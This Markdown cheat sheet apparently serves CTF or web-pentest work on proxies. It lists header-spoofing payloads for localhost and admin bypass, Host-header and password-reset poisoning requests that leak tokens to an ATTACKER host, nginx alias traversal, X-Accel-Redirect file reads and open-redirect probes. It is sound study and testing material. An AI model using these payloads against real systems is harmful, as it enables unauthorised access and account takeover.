# Proxy

## Headers

```http
Host: internal
X-Forwarded-Host: internal
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-Proto: https
```

## Host Header Injection

Use when the app builds absolute URLs, routes virtual hosts, or shares a cache based on the Host header:

```bash
curl -si http://HOST/ -H 'Host: ATTACKER'
curl -si http://HOST/ -H 'X-Forwarded-Host: ATTACKER'
curl -si http://HOST/ -H 'X-Forwarded-Server: ATTACKER'
curl -si http://HOST/ -H 'Forwarded: host=ATTACKER;proto=http'
curl -si http://HOST/ -H 'X-Forwarded-Proto: http'
```

Look for the injected value in:

- HTML links, script/stylesheet `src`, canonical URLs, Open Graph tags
- `Location` redirects
- password reset / email verification links
- CORS headers and JSON responses with absolute URLs
- cache keys and cached error pages (see [Cache](cache.md))

Password reset poisoning:

```http
POST /forgot-password HTTP/1.1
Host: ATTACKER
X-Forwarded-Host: ATTACKER
Content-Type: application/x-www-form-urlencoded

email=victim@example.com
```

Check the reset email/message; if the link points to `ATTACKER`, the token leaks.

Virtual host and routing bypasses:

```http
Host: localhost
Host: 127.0.0.1
Host: internal
Host: admin
Host: admin.HOST
Host: HOST:80
Host: HOST:443
Host: HOST.
X-Forwarded-Host: localhost
X-Forwarded-Prefix: /admin
```

Try them on admin/internal paths and check whether a proxy routes to a different backend or skips host-based access rules.

## Nginx Alias Traversal

When config has `location /static/ { alias /app/static/; }`:

```text
/static../flag.txt
/static/../flag.txt
/static../app.py
/static%2e%2e/flag.txt
```

## X-Accel / X-Sendfile

If user-controlled headers or upstream response can set these:

```http
X-Accel-Redirect: /internal/flag
X-Accel-Redirect: /protected/../../flag.txt
X-Sendfile: /flag.txt
```

## Frontend / Backend Mismatch

```text
/api/../admin
/api/%2e%2e/admin
/api;/admin
//admin
/%2fadmin
```

## Local Only Bypass

```http
X-Forwarded-For: 127.0.0.1
X-Forwarded-For: 127.0.0.1, 8.8.8.8
X-Real-IP: 127.0.0.1
Forwarded: for=127.0.0.1;host=localhost;proto=https
```

## Disable WAF Locally

Use when the challenge has an origin service behind a WAF/proxy. First prove the vulnerability on the origin, then re-enable the WAF and solve only the bypass.

```bash
# Docker compose: start only the origin.
docker compose up -d app
docker compose port app 3000

# Run one app container with a published port, without the WAF service.
docker compose run --rm -p 3000:3000 app

# If the origin only has expose:, temporarily publish it locally:
# app:
#   ports:
#     - "3000:3000"

# Node/Next style origin:
npm install
FLAG='CBC{FAKEFLAG}' npm run build
FLAG='CBC{FAKEFLAG}' npm start
```

PowerShell:

```powershell
npm install
$env:FLAG='CBC{FAKEFLAG}'; npm run build
$env:FLAG='CBC{FAKEFLAG}'; npm start
```

Compare:

```text
origin URL: http://127.0.0.1:3000/
WAF URL:    http://127.0.0.1:8080/
```

Keep the same exploit code and make only the URL configurable. If it works on origin but fails on WAF, the remaining problem is parser or normalization mismatch.

## Redirect Probes

If headers or parameters feed a redirect, test parser inconsistencies:

```text
/redirect?next=https://ATTACKER
/redirect?next=//ATTACKER
/redirect?next=///ATTACKER
/redirect?next=/\ATTACKER
/redirect?next=https://HOST@ATTACKER
/redirect?next=https://HOST.ATTACKER
/redirect?next=https:%2f%2fATTACKER
/redirect?next=%2f%2fATTACKER
/redirect?next=//ATTACKER%2f..%2f
/redirect?next=javascript:alert(1)
```

Open redirects chain well with OAuth `redirect_uri` validation bugs and password-reset token leaks. Check whether the endpoint validates the host, scheme, path prefix, or only a substring.

## Absolute URL

```http
GET http://internal/admin HTTP/1.1
Host: public
```

Also try absolute-form requests with userinfo, fragments, and encoded hosts:

```http
GET http://HOST@internal/admin HTTP/1.1
Host: public
```

Some proxies route absolute-form requests based on the request-target while the backend uses the `Host` header (or the reverse).
